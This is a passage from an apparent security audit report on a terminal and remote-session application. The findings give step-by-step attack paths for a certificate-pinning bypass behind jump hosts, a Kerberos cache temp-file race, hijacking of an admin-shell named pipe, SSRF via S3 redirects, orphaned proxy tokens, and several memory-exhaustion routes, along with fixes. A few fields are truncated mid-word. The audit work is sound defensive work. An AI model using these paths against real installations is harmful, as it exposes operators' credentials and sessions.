- **缺失的控制**：No cap on the number of bytes buffered; only a 40 s / 50 s wall-clock timeout bounds the read, and the local-read binding does check size before allocating (threat model S11 I4)
- **影响**：A single multi-gigabyte container file exhausts the backend process memory (A8); the fallback path also writes an unbounded temp file to /tmp on the host
- **前置条件**：Operator opens such a container file and the container can deliver data fast enough within 40-50 s
- **影响面**：own
- **修复方向**：Wrap the tar entry and the host stream in io.LimitReader with the same maximum the local read binding uses and return an error when the limit is exceeded
- **核查理由**：readTarSingleFile returns io.ReadAll(tr) (container_file_session.go:739) and the host-temp fallback does io.ReadAll(rs) (line 423) with no cap, whereas the comparable raw local read applies a stat-based size check before allocating (S11 I4).
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-804c8bdc18"></a>
#### X-804c8bdc18 RDP connection test passes the post-tunnel loopback address to the pin helper, so the probe still skips certificate pinning and SNI for a jump-host connection

- **等级**：低（`low`） · **置信**：high · **类别**：`improper-certificate-validation` · **来源步骤**：variant search
- **位置**：`backend/session/desktop_probe.go:151`
- **二次核查**：已确认 · 证据 backend/session/desktop_probe.go:142-151 with backend/session/rdp_pins.go:81-86 (loopback exemption) and app_terminal.go:399-402 (Host rewritten, target kept in TunnelTargetHost)
- **攻击者**：P1: a compromised or malicious SSH jump host, or an on-path attacker between that jump host and the real RDP server, which controls every byte of the RDP TLS leg the probe performs and the certificate it presents
- **到达路径**：app.go:4431-4437 TestConnection calls setupJumpHostTunnel for a config that names a jump host -> app_terminal.go:399-402 rewrites config.Host/Port to 127.0.0.1:<ephemeral> and keeps the real target only in TunnelTargetHost/Port -> test_connection.go:82 dispatches type rdp -> desktop_probe.go:142 target = JoinHostPort(config.Host, port) = 127.0.0.1:<ephemeral> -> desktop_probe.go:151 establishUpstream(ctx, target, target, ...) passes the rewritten address as both dial target and cacheKey -> rdp_session.go:705 handshakeTLSLeg(..., targetHostOf(target)) uses "127.0.0.1" as SNI -> rdp_session.go:725 checkRDPCertPin(target) -> rdp_pins.go:81-86 returns nil for any loopback target, so no fingerprint is ever compared or stored, and rememberTLSStrategy records the strategy under the loopback key
- **缺失的控制**：The probe must derive the client-visible destination from config.TunnelTargetHost/TunnelTargetPort (exactly as RDPSession.Connect does at rdp_session.go:63-69) and hand it to the pin/SNI path; as written it hands over the post-rewrite loopback address, which the pin helper deliberately exempts. This is the same root cause as the proxy path, but the caller is separate, so a fix inside establishUpstream that keys on the cacheKey argument still leaves the probe unfixed while line 151 passes `target`.
- **影响**：The operator's "Test connection" returns "rdp: handshake OK with 127.0.0.1:<port>" for whatever certificate the jump host presents, so a MITM in front of the real RDP host is confirmed as healthy instead of being refused the way a direct connection would be; the TLS-strategy cache is also warmed under the ephemeral loopback key that the session never reads, so the probe's stated purpose (warm the strategy the session reuses) does not hold across the tunnel. No credential is delivered on this path, so the gain is limited to a false trust signal and a mis-keyed cache entry.
- **前置条件**：The connection uses a jump host (TunnelSSHConnID set), the jump host or the path behind it is attacker-controlled, and the operator runs Test connection.
- **影响面**：none
- **修复方向**：In probeRDP compute destination the way RDPSession.Connect does (net.JoinHostPort(config.TunnelTargetHost, config.TunnelTargetPort) when TunnelTargetHost is set, else target) and pass it as the cacheKey argument of establishUpstream; then make establishUpstream key checkRDPCertPin and targetHostOf on cacheKey rather than target, so every caller that supplies the pre-tunnel destination gets the pin and the SNI.
- **核查理由**：Every step holds: setupJumpHostTunnel rewrites config.Host/Port and keeps the real target only in TunnelTargetHost/Port, probeRDP builds target from config.Host and passes it as both dial target and cacheKey (desktop_probe.go:151), which makes the SNI 127.0.0.1 and hits the loopback exemption in checkRDPCertPin; no credential is delivered on this path, so the gain is a false trust signal and a mis-keyed cache entry.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-ae3ae0b175"></a>
#### F-ae3ae0b175 Exported Kerberos credential cache is created by an external binary at a temp path this process no longer owns

- **等级**：低（`low`） · **置信**：medium · **类别**：`insecure-temporary-file` · **来源步骤**：unit review
- **位置**：`backend/session/kerberos.go:103`
- **二次核查**：已确认 · 证据 backend/session/kerberos.go:90-112
- **成立条件（conditional）**：the deployment's temporary directory is reachable by other local users (TMPDIR unset or pointing at a shared directory) and /usr/bin/kcc creates the destination with a mode wider than 0600 or follows a symlink already present at that name.
- **攻击者**：P6, an unprivileged local process on the operator's machine that can reach the temporary directory.
- **到达路径**：Kerberos GSSAPI authentication -> kerberos_client_nonwindows.go:15 kerberosCachePath -> kerberos.go:90 os.CreateTemp + kerberos.go:100 os.Remove(path) hands the name back to the shared directory -> kerberos.go:103 /usr/bin/kcc copy_cred_cache creates and fills the file -> kerberos.go:112 os.Chmod(path, 0600) runs only after the tickets are written
- **缺失的控制**：The credential cache is not created by this process with an exclusive, restricted-mode descriptor inside a directory it owns; the file is created by a third-party binary at a name the code has just released, and the mode is tightened only afterwards.
- **影响**：A local process that can read the file, or that wins the race to plant a symlink at that name, obtains the operator's Kerberos ticket-granting credential and can authenticate as the operator to Kerberized hosts.
- **前置条件**：The darwin path runs (GRB5CCNAME API: or no KRB5CCNAME), $TMPDIR is unset or points at a directory other local users can write, /usr/bin/kcc does not create the destination exclusively at 0600, and the race is won.
- **影响面**：other-users
- **修复方向**：Create a private directory with os.MkdirTemp("", "uniterm-krb5cc-") (mode 0700), pass filepath.Join(dir, "cc") to kcc, and remove the directory in the cleanup function instead of creating and deleting a file.
- **核查理由**：The code matches the finding exactly (CreateTemp, Close, Remove, kcc copy_cred_cache at the freed name, Chmod 0600 only afterwards), so the exported cache is created by a third-party binary at a name this process no longer owns; the deciding facts (kcc's create semantics and a shared temp directory) are outside this repository and are not the macOS default — the default per-user TMPDIR is mode 0700 and a same-uid process gains nothing — so the finding only holds in non-default deployments.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-5a775cd1cb"></a>
#### F-5a775cd1cb Elevated admin-shell broker pipe accepts any same-user client; the app never checks that the connected process is the broker it launched

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-client-authentication` · **来源步骤**：unit review
- **位置**：`backend/session/local_admin_windows.go:142`
- **二次核查**：已确认 · 证据 backend/session/local_admin_windows.go:142 (waitBrokerHello), pipe created with that DACL at backend/session/local_admin_windows.go:248-266
- **攻击者**：P6, an unprivileged local process running as the same user (the threat model lists it as trusted for nothing). It needs no credential: the pipe name is enumerable under `\\.\pipe\` and the pipe exists from CreateNamedPipe until the elevated broker connects, which spans the whole UAC prompt.
- **到达路径**：startElevatedPty creates `\\.\pipe\uniterm-pty-<hex>` with the DACL `D:P(A;;GA;;;<user SID>)` at backend/session/local_admin_windows.go:248 (same-user, any integrity level; PIPE_REJECT_REMOTE_CLIENTS only blocks SMB) -> the attacker opens the pipe and writes a ptyFrameHello frame -> waitBrokerHello at backend/session/local_admin_windows.go:142 returns nil on any hello frame, with no identity check -> startElevatedPty sends the spawn request at :224 and then relays every keystroke and resize frame -> the real broker's dialPtyBrokerPipe at backend/session/local_admin_broker_windows.go:538 gets ERROR_PIPE_BUSY and gives up after 10 s.
- **缺失的控制**：No verification of the connecting client. brokerProc (the handle returned by ShellExecuteEx at backend/session/local_admin_windows.go:190) is used only to detect an early exit, never to authenticate the peer; the comment at :233-237 states the pipe 'must not be reachable by anyone else on the machine', but the DACL admits every process of that user.
- **影响**：The terminal the operator believes is an administrator shell is the attacker's process: everything typed there (which may include administrator credentials) is disclosed to it, all output is forged, and the real elevated shell never starts. The attacker gains no elevation.
- **前置条件**：Windows build; the operator starts an admin:// shell; the attacker opens the enumerable pipe during the 30 s hello window, before the real broker finishes the UAC prompt.
- **影响面**：own
- **修复方向**：After the hello frame, call windows.GetNamedPipeClientProcessId on p.f and require the PID to equal that of brokerProc (or open the client process and require an elevated token); refuse and close the pipe otherwise, and fail closed when brokerProc is 0.
- **核查理由**：waitBrokerHello returns nil on the first ptyFrameHello from any client and brokerProc is used only to detect an early exit, so nothing proves the peer is the broker this process launched, and the DACL admits every same-user process.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-fc05ba1390"></a>
#### F-fc05ba1390 Local-pane file read (SftpLocalGetContent) has no size cap, unlike every sibling editor read

- **等级**：低（`low`） · **置信**：medium · **类别**：`unbounded-memory-read` · **来源步骤**：unit review
- **位置**：`backend/session/local_ops.go:188`
- **二次核查**：已确认 · 证据 backend/session/local_ops.go:188, app_file_transfer.go:330-346
- **成立条件（conditional）**：The server build is deployed with clients that the method policy admits to the GroupTenantFiles and GroupTenantStore groups, and the tenant can place or find a file larger than the process can hold inside a granted, confined directory.
- **攻击者**：P8, an authenticated client of the `-tags server` build that the method policy lets call GroupTenantFiles/GroupTenantStore (methods.go:196, :202, :247, :268); on desktop the same call is reachable by the renderer, which already has a local shell, so the gain there is nil.
- **到达路径**：client calls SftpLocalGetContent -> app_file_transfer.go:330 (grant + confineLocalPath checked, no size check) -> localFSOps.LocalGetContent -> os.ReadFile(p) at backend/session/local_ops.go:188 reads the whole file -> base64.StdEncoding.EncodeToString at app_file_transfer.go:346 doubles it in memory. Inferred step: the client obtains a grant over a directory it can fill, through LoadSettings at app.go:2884-2885 which grants settings.Terminal.SessionLogDir/ZmodemDownloadDir verbatim, or through the startup grants at app.go:600-601.
- **缺失的控制**：No size limit before the read. The same in-app editor read is capped everywhere else in this package: LocalFileSession.GetContent uses readFileCapped(..., maxEditorFileBytes) at backend/session/local_file_session.go:306 and WSLFileSession at backend/session/wsl_file_session.go:610, whose comment states that a multi-GB file must fail fast instead of being materialised with its base64 IPC copy.
- **影响**：One small request makes the backend allocate the whole file plus its base64 copy (A8, process availability); in the shared server process this is a memory spike that can stop the service for every tenant, while the data read stays inside the caller's own confinement root.
- **前置条件**：The server build is deployed; the tenant places a multi-GB file in a granted, confined directory (it can set Terminal.SessionLogDir through SaveSettings, which LoadSettings grants verbatim at app.go:2884-2885, or upload through SftpLocalPutContent) and keeps an SFTP session open.
- **影响面**：own
- **修复方向**：Replace os.ReadFile(p) in localFSOps.LocalGetContent with readFileCapped(p, maxEditorFileBytes) (already defined at backend/session/local_file_session.go:364).
- **核查理由**：local_ops.go:188 reads the whole file with os.ReadFile and app_file_transfer.go:346 doubles it as base64, while every other editor read in the package goes through a size cap; the impact is smaller than the finding states because the gateway starts one worker process per user (cmd/uniterm-gateway/main.go:571), so the spike normally kills only the attacker's own worker, not 'every tenant'.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-f5be3234c0"></a>
#### X-f5be3234c0 A Disconnect that lands while the UAC broker is starting leaves the elevated shell running and untracked

- **等级**：低（`low`） · **置信**：medium · **类别**：`teardown-races-privileged-state-creation` · **来源步骤**：lifecycle pass
- **位置**：`backend/session/local_session_windows.go:382`
- **二次核查**：已确认 · 证据 backend/session/local_session_windows.go:382-386 (s.admin/StatusConnected published with no s.quit re-check) and :814-819 (disconnectOnce spent with s.admin nil); backend/session/local_admin_broker_wi
- **攻击者**：The renderer: any script in the webview, an AI/tool action, or a connection's automation can call SessionStart and CloseSession, and it controls the admin:// shell path (and post-login script) of the connection it asks for.
- **到达路径**：renderer calls SessionStart (app_terminal.go:512) which launches launchConnectGoroutine (app_terminal.go:311) -> LocalSession.Connect blocks inside startElevatedPty for up to 30 s (backend/session/local_admin_windows.go:173, waitBrokerHello at :134) while the UAC prompt is up -> renderer immediately calls CloseSession -> SessionManager.Close (backend/session/manager.go:156) calls Disconnect (local_session_windows.go:814), which runs its disconnectOnce while s.admin is still nil (:819) and closes nothing -> the operator approves the prompt and Connect resumes, storing the live pipe at local_session_windows.go:382, setting StatusConnected at :383 and starting readLoop and runPostLoginScript at :385-386 -> readLoop returns at once because s.quit is closed (local_session_windows.go:711-717) without calling Disconnect again, and the disconnect once is already spent -> the administrator shell started at local_admin_windows.go:173 stays alive, receives the connection's post-login script through :386, and is unreachable from the app; it is only torn down whenever the os.File finalizer happens to close the pipe.
- **缺失的控制**：Connect never re-checks the session's quit state (or the disconnect once) after startElevatedPty returns, and the handle is published at :382 without being registered anywhere Disconnect can still see, so a teardown that completed before the spawn cannot close the state it was meant to revoke.
- **影响**：An administrator command shell and the connection's post-login script run after the operator closed the terminal, so the revocation the close was meant to perform is defeated for as long as the shell survives, and repeated create-then-close cycles leave several elevated shells behind that the app can neither show nor kill.
- **前置条件**：A local admin:// connection on a Windows build where uniTerm is not already elevated; CloseSession lands while Connect is blocked in startElevatedPty waiting for the broker hello (up to 30 s, the UAC prompt window); the operator then approves the UAC prompt so the broker spawns the shell.
- **影响面**：own
- **修复方向**：Make the handle registration and the teardown share one lock: in Connect, after startElevatedPty returns, take the session mutex, check the quit channel (or a disconnected flag set by Disconnect), and if it is already closed call tp.Close() and return an error instead of publishing it; have Disconnect read s.admin under the same mutex.
- **核查理由**：Read end to end: SessionStart launches Connect on a goroutine (app_terminal.go:280, 567), CloseSession → SessionManager.Close deletes the session and calls Disconnect (manager.go:150-160), whose sync.Once closes quit and finds s.admin still nil (local_session_windows.go:814-819), and Connect then stores the live relay at local_session_windows.go:382, sets StatusConnected and starts readLoop, which returns at once on the closed quit (local_session_windows.go:711-717) instead of calling Disconnect again — no step re-checks the quit state after startElevatedPty returns, so the elevated shell surv
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-f0bcb0779f"></a>
#### F-f0bcb0779f MCP command registry keeps every finished command's output for 10 minutes with no cap on entries

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/mcp_exec.go:182`
- **二次核查**：已确认 · 证据 backend/session/mcp_exec.go:176-189 (mcpOutputCap at :30, TTL at :26)
- **成立条件（conditional）**：The deployed MCP token the attacker holds carries the exec capability class and the MCP approval policy is confirm_write or looser, so read-class commands run without a dialog.
- **攻击者**：P7, an external MCP agent holding a uniTerm MCP token whose scope includes command execution; it controls the command text and the number of exec calls.
- **到达路径**：tool `exec_command` / `uniterm_exec` (backend/ai/mcp/tools.go:246, backend/ai/mcp/tools_job.go:317) -> gateExec (backend/ai/mcp/tools.go:305-320) returns without a dialog when the command grades RiskRead under the default confirm_write policy (backend/ai/mcp/risk.go readOnlyHeads) -> MCPExec (backend/session/mcp_exec.go:134) -> mcpRegisterCommand (backend/session/mcp_exec.go:176) stores the command in the process-wide map -> mcpRetireCommand (backend/session/mcp_exec.go:182) deletes it only 10 minutes after completion, while mcpOutputWriter (backend/session/mcp_exec.go:233-245) keeps up to mcpOutputCap = 256 KiB per stream alive
- **缺失的控制**：Only the number of concurrently running commands is bounded (backend/session/mcp_exec.go:143); nothing bounds the number of finished commands retained in mcpRegistry.commands, nor the total retained output bytes.
- **影响**：A read-class command (`seq`, `cat`, `journalctl`, ...) needs no approval and frees its concurrency slot as soon as it exits, but its entry keeps up to 512 KiB of stdout/stderr for ten minutes. A token holder can complete thousands of such commands per minute and exhaust the memory of the single backend process that holds every session and credential (A8, W6).
- **前置条件**：The token carries the exec class and the approval policy is confirm_write or looser so read-class commands need no dialog; the attacker must actually stream the bytes it retains.
- **影响面**：own
- **修复方向**：In mcpRegisterCommand, cap the registry: when the number of retained finished entries exceeds a small maximum (or the retained output exceeds a byte budget), evict the oldest finished entries; optionally clear the output buffers of a command as soon as it is reported once.
- **核查理由**：mcpRegisterCommand/mcpRetireCommand retain one entry per completed command for mcpCommandTTL while only the concurrent count is bounded, so memory grows without a ceiling; but retention is time-bounded and costs the attacker the same bytes it streams through its own grant, so the gain is a slow denial of service against its own host process.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-89c4c609d1"></a>
#### F-89c4c609d1 Session log pipeline retains an unterminated escape sequence and an unterminated line with no size cap

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-memory` · **来源步骤**：unit review
- **位置**：`backend/session/output_log.go:58`
- **二次核查**：已确认 · 证据 backend/session/output_log.go:58 and backend/session/output_log.go:248 (reached from app_terminal.go:1444 SetOutputLogWriter)
- **攻击者**：P1: the remote endpoint, which controls the bytes the session emits while session logging is on
- **到达路径**：remote output -> app_terminal.go:1444 SetOutputLogWriter(logger.WriteOutput) -> backend/session/output_log.go:612 Strip -> backend/session/output_log.go:58 keeps the whole unterminated CSI/OSC tail in s.pending and rescans it on every call; the same stream grows p.line at backend/session/output_log.go:248 when no newline arrives
- **缺失的控制**：Neither ansiStripper.pending nor lineProcessor.line has a maximum, and Strip re-scans the accumulated pending buffer from the start on each chunk, so cost grows quadratically.
- **影响**：With session logging enabled, a remote that emits 'ESC [' followed by an endless run of parameter bytes, or endless printable bytes without a newline, exhausts the backend's memory (A8); the operator must have logging on for this path to be live.
- **前置条件**：Session output logging enabled for the panel (auto-start, per-connection LogOnConnect, or a manual enable).
- **影响面**：own
- **修复方向**：Bound both buffers (for example drop the pending sequence and reset the line when pending or line exceeds a few KiB, as the 64 KiB cap in rdp_diagnostics.go:20 does for its trace buffer).
- **核查理由**：Strip keeps the whole unterminated escape tail in s.pending and Feed appends every printable byte to p.line with no maximum, and Strip rescans the accumulated pending buffer from byte 0 on each call, so cost is quadratic as well as unbounded.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c671d802ff"></a>
#### F-c671d802ff PPK Argon2 ceilings let an untrusted key file force a 1 GiB, 16-pass key derivation

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/session/ppk.go:245`
- **二次核查**：已确认 · 证据 backend/session/ppk.go:245-247 and backend/session/ppk.go:279 (derive) before verifyPPKMAC
- **攻击者**：P4: the author of a .ppk file the operator opens (a key bundle, a shared drive, a downloaded key)
- **到达路径**：operator selects a .ppk -> backend/session/ppk.go:42 parsePPK -> backend/session/ppk.go:123 ppkV3Keys -> backend/session/ppk.go:279 argon2 derivation with memory, passes and parallelism taken from the file headers up to the ceilings at ppk.go:245-247
- **缺失的控制**：The ceilings are 128 times PuTTY's default memory (8 MiB) and 16 times its pass count, so the limit the comment says exists to stop 'a crafted key file from forcing a huge allocation' does not bound the allocation at a useful size; the parameters are read from the untrusted file and only checked against these values.
- **影响**：One crafted key file makes the backend allocate 1 GiB and run up to 16 passes over it before the MAC is checked, which can exhaust memory on the operator's machine (A8).
- **前置条件**：The operator opens an attacker-authored, encrypted .ppk whose Argon2 headers are inside the accepted ceilings.
- **影响面**：own
- **修复方向**：Lower ppkArgon2MaxMemoryKiB to roughly 64 MiB, ppkArgon2MaxPasses to 4 and ppkArgon2MaxParallelism to 2, which still leaves ample headroom over PuTTY's defaults.
- **核查理由**：The only bound on the KDF parameters is the ceiling pair at ppk.go:245-247 (1 GiB / 16 passes), the values come straight from the file's headers, and ppkV3Keys calls derive before verifyPPKMAC runs.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-bd19015c0e"></a>
#### X-bd19015c0e A second Connect on a remote-desktop session orphans its proxy, so the old session-proxy token can never be revoked

- **等级**：低（`low`） · **置信**：high · **类别**：`revoked-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/session/rdp_session.go:102`
- **二次核查**：已确认 · 证据 backend/session/rdp_session.go:102 (s.proxy = proxy; Stop is only called from Disconnect at rdp_session.go:113)
- **攻击者**：Any caller that can call SessionStart with an existing remote-desktop session id (the renderer, or a remote client of the -tags server build: SessionStart is GroupRemote in backend/serverpolicy/methods.go:498), and afterwards any local process or stale page that still holds the first proxy URL
- **到达路径**：SessionStart accepts any session id and any config with no session-type check (app_terminal.go:512) -> a.launchConnectGoroutine (app_terminal.go:564) -> s.Connect (app_terminal.go:333) -> RDPSession.Connect builds a fresh proxy and its token (rdp_session.go:54, token at 78) -> proxy.Start registers the token in the process-global table (rdp_session.go:257, proxy_registry.go:47) -> s.proxy = proxy overwrites the handle to the previous proxy without calling Stop (rdp_session.go:102) -> the token of the previous proxy is never deleted, because unregisterSessionProxyHandler exists only in Stop (rdp_session.go:564, vnc_proxy.go:277, spice_proxy.go:208) and Stop is reached only from the current proxy (rdp_session.go:111, vnc_session.go:57, spice_session.go:59)
- **缺失的控制**：Connect must stop (or refuse to replace) an already-running proxy, and SessionStart must refuse the session types that CreateSession connects eagerly instead of calling Connect on them
- **影响**：Revocation stops working: CloseSession / Disconnect stops only the newest proxy, while the orphaned listener keeps serving /api/web/session-proxy/<old token> and still dials the same RDP/VNC/SPICE target with the credentials captured at construction, for the life of the process. Repeated calls also leak one listener, one Serve goroutine and one registry entry each (A8). The operator closes the session and believes access ended, but a holder of the earlier proxy URL keeps a working relay
- **前置条件**：a second Connect on the same RDP session id (SessionStart has no session-type and no connected check), and a party that already holds the earlier unguessable proxy token
- **影响面**：own
- **修复方向**：In RDPSession.Connect, VNCSession.Connect and SPICESession.Connect, under the session lock, call Stop() on any existing proxy before assigning the new one; and in SessionStart (app_terminal.go:512) reject session types other than the deferred set (ssh/local/telnet/mosh/serial) and channel clones, so Connect cannot be re-entered by session id
- **核查理由**：Connect assigns s.proxy without stopping the previous proxy and only the current proxy is ever unregistered, so the older token is never deleted; the gain stays in the operator's own session (the proxy relays bytes and holds no credentials, contrary to the finding's wording) and requires the holder to have the earlier token already.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-36354939ff"></a>
#### F-36354939ff Uncapped Redis reads let a hostile server drive unbounded memory in the backend

- **等级**：低（`low`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/redis_session.go:713`
- **二次核查**：已确认 · 证据 backend/session/redis_session.go:713-729
- **攻击者**：P1: a malicious or compromised Redis server, which controls the size of every reply; for ScanKeys the count also comes from the caller, which in the server variant is P8
- **到达路径**：App.RedisGetHashAll (app_database.go:656) -> redis_session.go:713 GetHashAll -> :714 HGETALL reply read whole into memory; the same shape at :943 GetSetAll (SMEMBERS), :1069 GetSortedSetRange (ZRANGEBYSCORE without LIMIT), :829 GetListRange, and :437-441 ScanKeys, where the caller-supplied count is passed to SCAN COUNT without an upper bound
- **缺失的控制**：No size cap on these reads, although the capped siblings GetHashFields (:790), GetSetMembers (:963) and GetZSetRangeCapped (:1057) exist and default to defaultRedisReadLimit.
- **影响**：A hostile or compromised Redis server can make the local backend allocate an arbitrarily large reply and exhaust memory (asset A8); in the server variant the same methods are bound for remote clients (backend/serverpolicy/methods.go:455-462), so one client can exhaust a shared process.
- **前置条件**：the operator opens the hash/set/list/sorted-set view of a key the hostile server inflates, or in the server variant any client calls the bound RedisGetHashAll/RedisGetSetAll methods (serverpolicy/methods.go:455-462)
- **影响面**：own
- **修复方向**：Bound these reads with defaultRedisReadLimit (route them through the capped variants or add LIMIT/COUNT), and clamp the ScanKeys count to a maximum before it reaches the server.
- **核查理由**：The missing row caps are real, but the deciding fact is that every Redis reply is buffered whole by the driver before any cap applies, so the added gain is only the extra accumulated copies rather than a new capacity.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-1819568034"></a>
#### F-1819568034 S3 ranged download follows redirects from the endpoint to arbitrary URLs

- **等级**：低（`low`） · **置信**：high · **类别**：`server-side-request-forgery` · **来源步骤**：unit review
- **位置**：`backend/session/s3_session.go:1325`
- **二次核查**：已确认 · 证据 backend/session/s3_session.go:122 (client construction) and backend/session/s3_session.go:1325 (s.client.Do)
- **攻击者**：P1, the S3-compatible endpoint; it answers the presigned ranged GET with a redirect to any URL it chooses
- **到达路径**：downloadObject -> s3DownloadRanged (backend/session/s3_session.go:1237) -> rangeGet (backend/session/s3_session.go:1310) -> s.client.Do (backend/session/s3_session.go:1325), where s.client is built at backend/session/s3_session.go:122 with no CheckRedirect, so the default follows up to ten redirects
- **缺失的控制**：No redirect policy on the shared HTTP client; the request is not restricted to the configured endpoint host or scheme
- **影响**：The operator's machine issues GETs to hosts only reachable from it (loopback services, link-local metadata) and stores the response in the download file; the attacker does not see the response, so the gain is limited to blind requests, but it is a capability the endpoint does not otherwise have
- **前置条件**：The operator downloads an object from a hostile/misbehaving S3 endpoint; a response body is captured only if the redirect target answers 206.
- **影响面**：own
- **修复方向**：Set CheckRedirect on s.client to refuse redirects (http.ErrUseLastResponse), or accept only a Location whose host equals the configured endpoint
- **核查理由**：s.client is built with only a cloned Transport and no CheckRedirect, so net/http's default policy follows up to ten redirects to any host and scheme while rangeGet calls s.client.Do on the redirecting URL.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-77f955274b"></a>
#### F-77f955274b SCP tree download writes each file directly under its final name instead of staging through .part

- **等级**：低（`low`） · **置信**：high · **类别**：`incomplete-download-left-in-place` · **来源步骤**：unit review
- **位置**：`backend/session/scp_session.go:960`
- **二次核查**：已确认 · 证据 backend/session/scp_session.go:960 (os.Create) versus backend/session/scp_session.go:1417 (writePartFile)
- **攻击者**：P1, the SSH host, which decides which C directives it sends and can stop or stall mid-file; also the operator cancelling
- **到达路径**：scpFetchTree -> fetchTree case 'C' (backend/session/scp_session.go:922) -> fetchTreeFile (backend/session/scp_session.go:946) -> os.Create(local) (backend/session/scp_session.go:960) writes straight to the destination; a cancel or mid-body error at backend/session/scp_session.go:979-987 leaves that file in place
- **缺失的控制**：No staging file on this path: the single-file download stages through writePartFile (backend/session/scp_session.go:1417), so the sibling path has the control and this one does not
- **影响**：A cancelled or interrupted recursive download truncates a local file the operator already had and leaves partial files under their final names, so the destination folder looks complete when it is not
- **前置条件**：A recursive SCP download into a folder that already holds files whose names match the remote entries, and a mid-file failure or cancel.
- **影响面**：own
- **修复方向**：Write each tree file through writePartFile (or an equivalent same-directory .part plus rename) instead of os.Create
- **核查理由**：fetchTreeFile writes each file with os.Create(local), which truncates the destination before any body byte arrives, whereas the sibling single-file download stages through writePartFile and renames only on completion.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-1891c98281"></a>
#### F-1891c98281 Recursive SFTP download pre-walks the whole remote tree with no depth, count or time bound

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/session/sftp_session.go:1436`
- **二次核查**：已确认 · 证据 backend/session/sftp_session.go:1436
- **攻击者**：P1, the remote SFTP server, which controls the shape and size of every listing it returns for a directory the operator downloads
- **到达路径**：Get(..., recursive) -> startDirTransfer calls dirSizeRemote synchronously before the task exists (backend/session/sftp_session.go:887, :1436-1454) -> downloadDir -> walkRemoteForDownload recurses once per remote directory and appends every file to a single in-memory slice (backend/session/sftp_session.go:1589-1623, :1652-1662)
- **缺失的控制**：No depth limit, no entry-count limit and no deadline on either walk; dirSizeRemote also runs without a context, so nothing cancels it, and the whole file list is materialised before the first byte is transferred
- **影响**：A hostile server can answer each ReadDir with one more subdirectory, or with a listing of unbounded length, so the local backend recurses until the goroutine stack or the heap is exhausted and the process dies (A8, W6); the binding call also hangs for as long as the server keeps answering
- **前置条件**：The operator must start a recursive download of a folder on the hostile server, and the server must produce an impractical number of levels or entries (one round trip per directory) before memory or stack is exhausted.
- **影响面**：own
- **修复方向**：Give both walks a maximum depth and entry count (fail the transfer with a clear error beyond them) and a deadline, and feed entries to the worker pool as they are found instead of collecting them in one slice
- **核查理由**：No depth, count or deadline bound exists on dirSizeRemote (sftp_session.go:1436) or walkRemoteForDownload (:1589), and the size pass takes no context, so the missing limits are real; but reaching exhaustion needs millions of server round trips or an enormous single listing, so the practical gain is a stuck or slowly growing backend rather than a one-shot crash.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-6e2c59c929"></a>
#### F-6e2c59c929 SMB directory-size walk recurses on server-controlled listings with no depth or cycle limit

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-recursion` · **来源步骤**：unit review
- **位置**：`backend/session/smb_session.go:885`
- **二次核查**：已确认 · 证据 backend/session/smb_session.go:885
- **攻击者**：P1, a malicious or compromised SMB file server; it controls every directory entry name and every listing it returns for a path the client asks for
- **到达路径**：operator starts a recursive download (Get(..., recursive=true) at smb_session.go:678 -> downloadDir smb_session.go:903) -> calcSmbRemoteDirSize reads the server listing with share.ReadDir (smb_session.go:879) -> every entry marked as a directory is recursed into with smbJoin(remoteDir, e.Name()) (smb_session.go:885) with no name validation and no visited/depth set -> a server that answers each deeper path with another directory entry (the library filters only the exact names "." and "..", and only in the query-directory response decoder) keeps the recursion growing; the same unbounded walk exists in downloadDir (smb_session.go:929), where each level also creates a local directory (smb_session.go:908). Inferred step: the goroutine stack grows until the Go runtime's stack limit aborts the process, which is not recoverable
- **缺失的控制**：No limit on recursion depth and no check that a listing name is a plain single component before it is joined and walked; the sibling path that writes to disk does validate names (safeDownloadChild at smb_session.go:924) but the size walk does not
- **影响**：A hostile file server kills the local backend process with one recursive download (A8): every other live session, terminal and transfer in the operator's app is lost, and the walk can also create unbounded directories on the operator's disk (A2).
- **前置条件**：The operator must start a recursive download from the hostile server, and the server must answer an impractically long directory chain (one round trip per level) before the goroutine stack or the local disk is exhausted.
- **影响面**：own
- **修复方向**：Validate each entry with utils.SafeRemoteName and cap the walk (a maximum depth, or a set of already-visited remote paths) in both calcSmbRemoteDirSize and downloadDir before recursing.
- **核查理由**：There is no recursion bound at smb_session.go:885 or in downloadDir, and the size walk takes no context, so cancel does not stop it; the name check the sibling path uses is genuinely absent there, but reaching a fatal stack overflow needs millions of round trips, so the gain is slow and largely theoretical.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-00fbe152ca"></a>
